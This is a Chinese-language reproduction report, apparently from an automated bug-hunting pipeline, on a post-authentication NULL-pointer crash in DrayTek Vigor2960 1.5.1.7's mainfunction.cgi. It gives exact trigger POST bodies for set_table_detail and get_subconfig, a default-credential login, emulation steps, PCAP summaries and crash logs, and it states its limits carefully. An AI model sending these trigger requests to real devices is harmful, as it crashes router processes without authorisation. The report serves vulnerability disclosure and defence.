# VULN-unknown-config-crash —— DrayTek Vigor2960 1.5.1.7 认证后 `set_table_detail` / `get_subconfig` 未知 config 名触发 mainfunction.cgi SIGSEGV（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`/etc/version` = `Vigor2960 / 1.5.1.7_Beta / 1.0 / 2026-09-01 20:42:20`，来自 `V2960_1517.all`）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 JSON/配置表动作分发（action 表在 file offset 0x363f8，共 138 条），`action=set_table_detail` 与 `action=get_subconfig` 按表单字段 `config` 查配置表；查不到（未注册的名字）时继续用 NULL 指针 → SIGSEGV
- 触发：认证后 POST `/cgi-bin/mainfunction.cgi`：
  - `action=set_table_detail&config=nosuchconfig&table=general&sectiontype=status&presection=x&rtick=...`
  - `action=get_subconfig&config=nosuchconfig&rtick=...`
- 可观察现象（对照 → 触发）：
  - 对照：同两个 action 用已注册 `config=apmd` → HTTP 200，81 字节 JSON，`"status": 0`，lighttpd 日志无新增 `signal 11`
  - 上下文：兄弟 action `get_table_detail` 用同一个未知名字 `nosuchconfig` → HTTP 200，82 字节 JSON，`"status": -2`（优雅报错，不崩）——说明崩溃是这两个 handler 未处理 NULL，而不是分发层通用失败
  - 触发：两个 action 用 `config=nosuchconfig` → HTTP 200 且 **0 字节 body**，容器 lighttpd 日志各新增 `qemu: uncaught target signal 11 (Segmentation fault) - core dumped` 等记录；崩溃后 lighttpd 仍存活（`GET /mobile/index.html` → HTTP 200，9776 字节）
- 证据（本目录）：
  - `evidence/VULN-unknown-config-crash.pcap` —— 116 帧真实 dumpcap 抓包（sha256 `40808f2cc719f1ebeee2c9bdff2976e8604c2de2c8aceb9e9f67c1b83826d235`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-unknown-config-crash.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 需要管理员认证（出厂默认凭据 `admin/admin`，仅本地仿真环境）；未认证请求会被会话校验拒绝，不会到达这两个 handler
- 崩溃判据取两条独立证据：HTTP 侧（200 且 0 字节 body）与容器内 vendor lighttpd 日志新增的 `signal 11` 记录（PoC 用 `docker exec <容器> cat /fw/tmp/log/lighttpd/lighttpd.out` 读取，容器名默认 `vigor2960-1517`，可用 `--container` / `VIGOR_CONTAINER` 覆盖）
- 对照请求 `set_table_detail config=apmd` 走正常路径，会在容器里执行一次 `/bin/config_apply`（仿真里该脚本报 `Syntax error: -`，不崩、未改配置）
- 该崩溃是**每请求一个 CGI 子进程**的 SIGSEGV，lighttpd 主进程存活；不构成 web 服务持续不可用
- 明确规定不覆盖：其他 action 的未知 config 行为；崩溃点的精确指令（未做 gdb 回溯定位）；真机

## 3. 复现环境

- 固件：`Vigor2960_v1.5.1.7.zip`（sha256 `996316fa351d41c31ab68de364e5bf88c3f332e5873adf5bf9d5a8fa44cad185`）内 `V2960_1517.all`（sha256 `3367ec205f75bc0e02182f45d87484f0192f8951cb52866861820208d203584c`）；UBIFS rootfs 解包到镜像 `/fw`
- 架构：ARM 32-bit EABI4 LSB（glibc 2.7），容器内 `qemu-arm-static` + `chroot /fw` 跑 vendor lighttpd（mod_cgi 调 `mainfunction.cgi`）；镜像内 `ulimit -c 0`（LAB_CORE=1 才开 core），所以 `qemu` 仍打印 `uncaught target signal 11 ... - core dumped` 但不落 GB 级 core 文件
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`，验证完 `docker rm -f vigor2960-1517`
- lighttpd 日志在容器内 `/fw/tmp/log/lighttpd/lighttpd.out`
- 与真实设备的差异：qemu-user 仿真、无内核模块/无 `/proc`（日志可见 `cat: /proc/uptime: No such file or directory`）；崩溃日志前缀是 qemu-user 的 `qemu: uncaught target signal 11`

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
bash "$KIT/scripts/repro-verify.sh" "$PROJ/poc/vuln-unknown-config-crash.py" \
     --target http://127.0.0.1:18096 --cve VULN-unknown-config-crash \
     --project "$PROJ" --capture-port 18096 --update-manifest
docker rm -f vigor2960-1517
```

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-unknown-config-crash.py --target http://127.0.0.1:18096 --container vigor2960-1517`（`REPRO_NONCE` 由 `repro-verify.sh` 注入，PoC 把它放进每个请求的 `X-Repro-Nonce` 头）。PoC 依赖本机 `docker exec` 读取容器内 lighttpd 日志作为崩溃判据；没有容器日志通道时判据不成立（PoC 会 FAIL，不伪装成功）。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-unknown-config-crash.pcap`，116 帧，27348 字节，sha256 `40808f2cc719f1ebeee2c9bdff2976e8604c2de2c8aceb9e9f67c1b83826d235`
- 本次运行 nonce：`RV-fa0ae2081436a3806e47f2d8`（见 `MANIFEST.json`；PCAP 原始字节里可检索到它，证明抓包来自本次 PoC 运行）
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18096`，started_at=`2026-12-21T05:11:39Z`，stopped_at=`2026-12-21T05:11:45Z`，tag=`rv-VULN-unknown-config-crash-1797829899-1211781`
- 复核：`capinfos evidence/VULN-unknown-config-crash.pcap`；`grep -a 'RV-fa0ae2081436a3806e47f2d8' evidence/VULN-unknown-config-crash.pcap`
- 逐流摘要（`tshark -r ... -Y 'http.request'`，7 个 POST + 1 个 GET）：

| 帧 | 请求 body（POST `/cgi-bin/mainfunction.cgi`，解码后） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=get_validation_code&rtick=...` | 12 | 200 |
| 20 | `action=login&formusername=YWRtaW4=&formpassword=YWRtaW4=&formcaptcha=bnVsbA==&rtick=...` | 26 | 200，`admin` |
| 36 | `action=set_table_detail&config=apmd&table=general&sectiontype=status&presection=x&rtick=...`（对照） | 42 | 200，81 B JSON `"status": 0` |
| 52 | `action=get_subconfig&config=apmd&sectiontype=status&rtick=...`（对照） | 58 | 200，81 B JSON `"status": 0` |
| 68 | `action=get_table_detail&config=nosuchconfig&rtick=...`（上下文：兄弟 action 优雅报错） | 74 | 200，82 B JSON `"status": -2` |
| 84 | `action=set_table_detail&config=nosuchconfig&table=general&sectiontype=status&presection=x&rtick=...`（触发） | 88 | 200，0 B |
| 98 | `action=get_subconfig&config=nosuchconfig&rtick=...`（触发） | 102 | 200，0 B |
| 110 | GET `/mobile/index.html`（触发后存活检查） | 112 | 200，9776 B |

### 5.2 关键响应 / 日志

- 对照（`set_table_detail config=apmd`）：HTTP 200，正文 `{"response": {"status": 0,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}`，无新增 `signal 11`
- 对照（`get_subconfig config=apmd`）：HTTP 200，正文 `{"response": {"data": [],"status": 0,"startRows": 0,"endRow": 0,"totalRows": 0}}`，无新增 `signal 11`
- 上下文（`get_table_detail config=nosuchconfig`）：HTTP 200，正文 `{"response": {"status": -2,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}`，无新增 `signal 11`
- 触发（`set_table_detail config=nosuchconfig`）：HTTP 200，0 字节 body；`signal 11` 行计数 0 → 1
- 触发（`get_subconfig config=nosuchconfig`）：HTTP 200，0 字节 body；`signal 11` 行计数 1 → 2
- 本次运行在容器 lighttpd 日志中的相关原文（`docker exec vigor2960-1517 cat /fw/tmp/log/lighttpd/lighttpd.out`）：

```
cat: /tmp/.uci/apmd: No such file or directory
cat: /proc/uptime: No such file or directory
cat: /proc/uptime: No such file or directory
/bin/config_apply: /bin/config_apply: 101: Syntax error:  -
qemu: uncaught target signal 11 (Segmentation fault) - core dumped
qemu: uncaught target signal 11 (Segmentation fault) - core dumped
2026-12-21 05:11:45: (mod_cgi.c.601) cgi died, pid: 1218
2026-12-21 05:11:45: (mod_cgi.c.1316) cleaning up CGI: process died with signal 11
```

（前 4 行来自两次 `config=apmd` 对照的正常路径；后 4 行是两次未知 config 触发对应的 2 次 SIGSEGV，时间戳 05:11:45 与响应对齐。）

- 触发后 `GET /mobile/index.html` → HTTP 200，9776 字节，确认 lighttpd 主进程存活

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 认证 | `action=login`（admin/admin） | 200 正文 `admin` + `Set-Cookie: SESSION_ID_VIGOR` | 200 `admin` |
| 对照 1 | `set_table_detail config=apmd` | 200，`"status": 0`，无崩溃 | 200，81 B，`"status": 0`；计数 0→0 |
| 对照 2 | `get_subconfig config=apmd` | 200，`"status": 0`，无崩溃 | 200，81 B，`"status": 0`；计数 0→0 |
| 上下文 | `get_table_detail config=nosuchconfig` | 优雅报错 `status: -2`，无崩溃 | 200，82 B，`"status": -2`；计数 0→0 |
| 触发 1 | `set_table_detail config=nosuchconfig` | CGI 崩溃 | 200（0 B）；计数 0→1，日志有 `qemu: uncaught target signal 11` |
| 触发 2 | `get_subconfig config=nosuchconfig` | CGI 崩溃 | 200（0 B）；计数 1→2，日志有 `qemu: uncaught target signal 11` |
| 存活 | 触发后 `GET /mobile/index.html` | lighttpd 仍服务 | 200，9776 B |

## 7. 没测 / 未成功的部分（如实边界）

- 崩溃判据是“HTTP 200 空 body + 容器 lighttpd 日志新增 `signal 11` 行”，**未做 gdb 回溯**定位具体是哪个空指针解引用指令
- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，仅 vendor lighttpd + mainfunction.cgi）验证，未上真机；未验证其他固件版本
- 只测了 `set_table_detail`、`get_subconfig` 与 `get_table_detail` 三个 action；hunt 阶段 worker 曾把 `get_table_detail` 也报成崩溃，主 agent 复采失败（返回 status -2），本复现同样确认它**不崩**
- 需要管理员会话（PR:H）；未测其他未注册 config 名（`nosuchconfig` 之外的取值）是否有同样行为，也未测特制 config 名造成的内存破坏（只验证了确定性 SIGSEGV）
- 影响限于每请求 CGI 子进程崩溃（lighttpd 存活），未证明可造成持续性 DoS；未修改任何配置
- `evidence/VULN-unknown-config-crash.pcap` 里可见实验环境默认口令 `admin/admin` 的 base64 与会话 Cookie 值（出厂默认、仅本地仿真）
- hunt 阶段的证据（sealed JSON、无 PCAP）在归档目录 `../draytek_vigor2960_1.5.1.7_build/hunt/findings/VULN-unknown-config-crash.md`

## 8. 参考

- 本固件静态分析：action 表 `mainfunction.cgi` file offset 0x363f8（138 条，含 `set_table_detail` / `get_table_detail` / `get_subconfig`）；反汇编存档 `../draytek_vigor2960_1.5.1.7_build/work/dis17.txt`
- CWE-476: NULL Pointer Dereference
